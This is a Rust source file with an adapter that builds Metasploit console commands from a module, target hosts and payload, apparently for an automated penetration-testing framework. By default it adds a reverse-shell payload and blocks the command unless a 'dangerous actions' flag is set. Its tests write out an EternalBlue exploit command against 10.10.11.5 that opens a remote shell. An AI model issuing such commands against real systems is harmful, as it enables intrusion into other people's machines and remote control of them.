use crate::backends::{Ability, AbilityParams, RiskScore};

pub struct Metasploit;

impl Ability for Metasploit {
    fn id(&self) -> &'static str { "metasploit_exploit" }
    fn name(&self) -> &'static str { "Metasploit" }
    fn category(&self) -> &'static str { "exploit" }

    /// msfmcpd (the Metasploit MCP daemon) gates exploitation behind
    /// enable_dangerous_actions=true by default; this adapter mirrors that gate rather than
    /// silently bypassing it.
    fn build_command(&self, params: &AbilityParams) -> Result<String, String> {
        let module = params.get("module").ok_or("missing required param: module")?;
        let rhosts = params.get("rhosts").ok_or("missing required param: rhosts")?;
        let payload = params.get("payload").unwrap_or("generic/shell_reverse_tcp");
        let dangerous = params.get("enable_dangerous_actions").unwrap_or("false");
        if dangerous != "true" {
            return Err("msfmcpd gates exploitation modules behind enable_dangerous_actions=true".to_string());
        }
        Ok(format!(
            "msfconsole -q -x \"use {module}; set RHOSTS {rhosts}; set PAYLOAD {payload}; run; exit\""
        ))
    }

    fn editable_fields(&self) -> &'static [&'static str] {
        &["module", "rhosts", "payload", "enable_dangerous_actions"]
    }

    fn risk(&self) -> RiskScore {
        RiskScore { detection_risk: 0.7, reversibility: 0.3, blast_radius: 0.9 }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_exact_command_when_gated_open() {
        let p = AbilityParams::new()
            .with("module", "exploit/windows/smb/ms17_010_eternalblue")
            .with("rhosts", "10.10.11.5")
            .with("enable_dangerous_actions", "true");
        let cmd = Metasploit.build_command(&p).unwrap();
        assert_eq!(
            cmd,
            "msfconsole -q -x \"use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.10.11.5; set PAYLOAD generic/shell_reverse_tcp; run; exit\""
        );
    }

    #[test]
    fn refuses_without_dangerous_gate() {
        let p = AbilityParams::new()
            .with("module", "exploit/windows/smb/ms17_010_eternalblue")
            .with("rhosts", "10.10.11.5");
        let err = Metasploit.build_command(&p).unwrap_err();
        assert_eq!(err, "msfmcpd gates exploitation modules behind enable_dangerous_actions=true");
    }
}
